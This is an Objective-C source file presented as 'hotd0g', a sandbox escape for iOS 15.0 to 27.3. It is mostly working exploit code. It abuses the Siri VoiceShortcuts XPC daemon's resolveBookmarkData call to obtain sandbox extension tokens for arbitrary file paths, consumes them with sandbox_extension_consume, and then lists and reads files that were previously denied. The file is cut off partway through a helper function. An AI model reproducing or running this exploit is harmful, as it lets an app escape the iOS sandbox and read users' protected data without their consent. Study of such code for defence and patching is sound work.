//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "Hotd0gShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <limits.h>
#import <objc/runtime.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <xpc/xpc.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
/// True once the daemon has answered anything (the harness control or any resolve).
/// Before that the channel is unproven: hd_connect reports failure but keeps it, so
/// the one interesting call can still be attempted instead of only re-timing out.
static BOOL gConnReady = NO;
/// Set by the interruption/invalidation handlers. Such a connection cannot be
/// revived by sending more calls, so hd_connect must build a fresh one instead of
/// holding on to the dead channel (which is what kept every retry failing).
static BOOL gConnDead = NO;

/// Last connection-level events, in order. "no reply" alone cannot distinguish a
/// refused mach lookup from a daemon that got the message and said nothing, so the
/// interruption/invalidation/error handlers record what actually happened.
static NSMutableArray<NSString *> *gConnEvents = nil;
static NSObject *ConnEventsLock(void) {
    static NSObject *o;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ o = [NSObject new]; });
    return o;
}
static void ConnEvent(NSString *s) {
    @synchronized (ConnEventsLock()) {
        if (!gConnEvents) gConnEvents = [NSMutableArray array];
        NSString *line = [NSString stringWithFormat:@"+%.1fs %@",
                          [NSDate timeIntervalSinceReferenceDate], s];
        [gConnEvents addObject:line];
        if (gConnEvents.count > 12) [gConnEvents removeObjectAtIndex:0];
    }
}

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static NSString *gLoadSummary = nil;

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    NSMutableArray<NSString *> *summary = [NSMutableArray array];
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        const char *base = strrchr(paths[i], '/') + 1;
        L(@"dlopen %s -> %s", base, h ? "ok" : dlerror());
        [summary addObject:[NSString stringWithFormat:@"%s=%s", base, h ? "ok" : "FAIL"]];
    }
    gLoadSummary = [summary componentsJoinedByString:@" "];
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

/// The daemon's NSXPC listener invalidates the whole connection when it receives a
/// selector its exported interface does not declare — the client sees 4097/INTERRUPTED
/// with no reply. So before using a selector as a harness control, ask the protocol.
static BOOL ProtocolHasSelector(Protocol *p, SEL sel) {
    if (!p) return NO;
    for (int required = 1; required >= 0; required--) {
        unsigned int n = 0;
        struct objc_method_description *l =
            protocol_copyMethodDescriptionList(p, required ? YES : NO, YES, &n);
        BOOL found = NO;
        if (l) {
            for (unsigned i = 0; i < n; i++)
                if (sel_isEqual(l[i].name, sel)) { found = YES; break; }
            free(l);
        }
        if (found) return YES;
    }
    return NO;
}

static NSString *ProtocolSummary(void) {
    Protocol *p = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!p) return @"absent";
    unsigned int req = 0, opt = 0;
    struct objc_method_description *r = protocol_copyMethodDescriptionList(p, YES, YES, &req);
    struct objc_method_description *o = protocol_copyMethodDescriptionList(p, NO, YES, &opt);
    NSString *rtype = @"-";
    for (unsigned i = 0; r && i < req; i++) {
        if (sel_isEqual(r[i].name, @selector(resolveBookmarkData:completion:)) && r[i].types) {
            NSString *t = @(r[i].types);
            rtype = t.length > 220 ? [[t substringToIndex:220] stringByAppendingString:@"..."] : t;
        }
    }
    if (r) free(r);
    if (o) free(o);
    return [NSString stringWithFormat:@"required=%u optional=%u control=%d resolve=%d resolveTypes=%@",
            req, opt,
            ProtocolHasSelector(p, @selector(getVoiceShortcutsWithCompletion:)) ? 1 : 0,
            ProtocolHasSelector(p, @selector(resolveBookmarkData:completion:)) ? 1 : 0,
            rtype];
}

/// NSXPC only decodes a reply object whose class the interface allows for that reply
/// slot. resolveBookmarkData: hands back an FPSandboxingURLWrapper, and a decode
/// failure surfaces to us as 4097/INTERRUPTED with no useful error — which is
/// indistinguishable from the daemon refusing us. Merge the class in on every
/// interface we put on the wire.
static void AllowWrapperClass(NSXPCInterface *iface) {
    if (!iface) return;
    SEL sel = @selector(resolveBookmarkData:completion:);
    Class wrapper = NSClassFromString(@"FPSandboxingURLWrapper");
    @try {
        NSSet *existing = [iface classesForSelector:sel argumentIndex:0 ofReply:YES];
        NSMutableSet *merged = existing ? [existing mutableCopy] : [NSMutableSet set];
        if (wrapper) [merged addObject:wrapper];
        if (merged.count) [iface setClasses:merged forSelector:sel argumentIndex:0 ofReply:YES];
    } @catch (NSException *e) {
        L(@"AllowWrapperClass skipped: %@", e.reason ?: @"exception");
    }
}

/// Bookmark of our own tmp dir. The daemon can resolve this without any privilege,
/// so a reply proves the channel accepted us and our reply classes decode.
static NSData *SelfProbeBookmark(void) {
    NSString *tmp = NSTemporaryDirectory() ?: NSHomeDirectory();
    if (!tmp.length) return nil;
    return [[NSURL fileURLWithPath:tmp] bookmarkDataWithOptions:0
                               includingResourceValuesForKeys:nil
                                                relativeToURL:nil error:NULL];
}

/// M7C10's connectivity test: send the real selector the daemon serves. Any reply
/// (even one carrying an NSError) proves the listener accepted the connection; the
/// upstream harness control is deliberately not used, because siriactionsd has been
/// seen to gate or interrupt it on unentitled/iOS 27 builds. A wrapper/scope is not
/// required — resolving our own path can legitimately come back without a new token.
static BOOL ProbeConnectionReplies(id proxy, NSData *bm, NSTimeInterval timeout,
                                   NSString **outErr, long *outCode) {
    if (!proxy || !bm.length) { if (outErr) *outErr = @"nothing to probe"; return NO; }
    __block BOOL replied = NO;
    __block NSString *err = nil;
    __block long code = 0;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        replied = YES;
        if (e) {
            code = (long)e.code;
            err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                   e.localizedDescription ?: @""];
        }
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.0fs", timeout];
        return NO;
    }
    if (outCode) *outCode = code;
    if (!replied) { if (outErr) *outErr = @"no completion for resolveBookmarkData"; return NO; }
    if (err) { if (outErr) *outErr = err; return NO; }
    return YES;
}

/// Build one connection into the globals, then prove it with the real call.
/// On any failure the connection is invalidated and the globals are cleared.
static BOOL OpenAndProbeConnection(BOOL useLocal, NSData *bm,
                                   NSString **outErr, long *outCode) {
    if (gConn) { @try { [gConn invalidate]; } @catch (NSException *__unused ex) {} }
    gConn = nil;
    gProxy = nil;
    gConnReady = NO;
    gConnDead = NO;

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { if (outErr) *outErr = @"NSXPCConnection absent"; return NO; }
    id conn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                    withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                    withObject:@(0)];
    if (!conn) { if (outErr) *outErr = @"could not create NSXPCConnection"; return NO; }
    gConn = conn;

    Protocol *real = useLocal ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"interface built from LOCAL HDVoiceShortcuts declaration");
    AllowWrapperClass(iface);
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{ gConnDead = YES; ConnEvent(@"connection INTERRUPTED"); L(@"!! INTERRUPTED"); }];
    [gConn setInvalidationHandler:^{ gConnDead = YES; ConnEvent(@"connection INVALIDATED"); L(@"!! INVALIDATED"); }];
    [gConn resume];
    ConnEvent(@"connection resumed");
    L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed");

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        ConnEvent([NSString stringWithFormat:@"proxy error %@ %ld %@", e.domain, (long)e.code,
                   e.localizedDescription ?: @""]);
        L(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
    }];

    BOOL ok = ProbeConnectionReplies(gProxy, bm, 5, outErr, outCode);
    if (!ok) {
        ConnEvent([NSString stringWithFormat:@"connection probe failed: %@",
                   (outErr && *outErr) ? *outErr : @"?"]);
        @try { [gConn invalidate]; } @catch (NSException *__unused ex) {}
        gConn = nil;
        gProxy = nil;
        gConnDead = NO;
    }
    return ok;
}

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    // Already connected: hand back the live proxy instead of building a second
    // connection over the globals the first proxy still points at. Two concurrent
    // connects previously released gConn underneath an in-flight proxy and trapped.
    if (gProxy && gConn && gConnDead) {
        ConnEvent(@"dropping dead connection before rebuild");
        [gConn invalidate];
        gConn = nil;
        gProxy = nil;
        gConnReady = NO;
        gConnDead = NO;
    }
    if (gProxy && gConn) {
        [lock unlock];
        if (gConnReady) {
            L(@"hd_connect: reusing the live connection");
            return @{ @"ok": @YES, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                      @"control": @"reused (probe passed)", @"shortcutCount": @(-1) };
        }
        // Unproven but not known dead: let the caller try resolveBookmarkData on it
        // rather than paying for another connection.
        return @{ @"ok": @NO, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"unanswered (connection kept for direct calls)",
                  @"error": @"connection had not replied yet" };
    }
    LoadFrameworks();

    NSData *bm = SelfProbeBookmark();
    if (!bm.length) {
        [lock unlock];
        return @{ @"ok": @NO, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"none", @"error": @"self probe bookmark failed" };
    }

    BOOL hasReal = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
    BOOL useLocal = !hasReal;                  // no real protocol: local is the only option
    NSString *err = nil, *ladder = nil;
    long code = 0;

    BOOL ok = OpenAndProbeConnection(useLocal, bm, &err, &code);
    if (!ok) {
        ladder = [NSString stringWithFormat:@"%@ (code=%ld)", err ?: @"failed", code];
        // M7C10 ladder: one retry after a short pause (cold daemon spin-up), then
        // the local protocol declaration if the daemon rejected the real one.
        if (code == 4097) {
            usleep(150 * 1000);
            err = nil; code = 0;
            ok = OpenAndProbeConnection(useLocal, bm, &err, &code);
            if (!ok) {
                ladder = [ladder stringByAppendingFormat:@" | retry %@ (code=%ld)",
                          err ?: @"failed", code];
                if (code == 4097 && !useLocal) {
                    err = nil; code = 0;
                    useLocal = YES;
                    ok = OpenAndProbeConnection(YES, bm, &err, &code);
                    if (!ok)
                        ladder = [ladder stringByAppendingFormat:@" | local %@ (code=%ld)",
                                  err ?: @"failed", code];
                }
            }
        }
    }
    if (!ok) {
        ConnEvent([NSString stringWithFormat:@"connect failed: %@", ladder ?: @"?"]);
        L(@"CONNECT failed: %@", ladder ?: err);
        [lock unlock];
        return @{ @"ok": @NO, @"protocolReal": @(hasReal),
                  @"control": @"none",
                  @"error": ladder ?: err ?: @"connect failed" };
    }
    gConnReady = YES;
    [lock unlock];
    return @{ @"ok": @YES, @"protocolReal": @(hasReal),
              @"control": useLocal ? @"resolve probe passed (local protocol)"
                                   : @"resolve probe passed (real protocol)",
              @"shortcutCount": @(-1) };
}

NSDictionary *hd_grant(NSString *path) {
    if (!gProxy || gConnDead) {
        NSDictionary *c = hd_connect();
        // hd_connect can report a failed harness control while still holding a live
        // channel; the resolve call below is the real test, so only bail with no proxy.
        if (!gProxy)
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // bookmarkDataWithOptions: fails (NSCocoaError 260) for a path that cannot be
    // lstat'd, so such a path cannot be probed this way at all. errno=2 in the
    // pre-state means UNTESTED, not denied.
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> UNTESTED, bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@ — UNTESTED, not denied",
                             before[@"errnoValue"]] };
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            wrapperClass = NSStringFromClass([wo class]);
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
            }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        L(@"  resolveBookmarkData -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle > 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"tokenPreview": TokenPreview(scope),
              @"before": before,
              @"after": after };
}




NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (proxy == gProxy) ConnEvent([NSString stringWithFormat:@"resolve NO REPLY within %.1fs", timeout]);
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    // Any reply at all proves the channel works, even if the harness control did not
    // (a selector missing from this OS build is not a dead connection).
    if (proxy == gProxy && gConn && !gConnReady) {
        gConnReady = YES;
        gConnDead = NO;   // a reply outranks a stale interruption flag
        ConnEvent(@"daemon replied to resolveBookmarkData (channel live)");
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
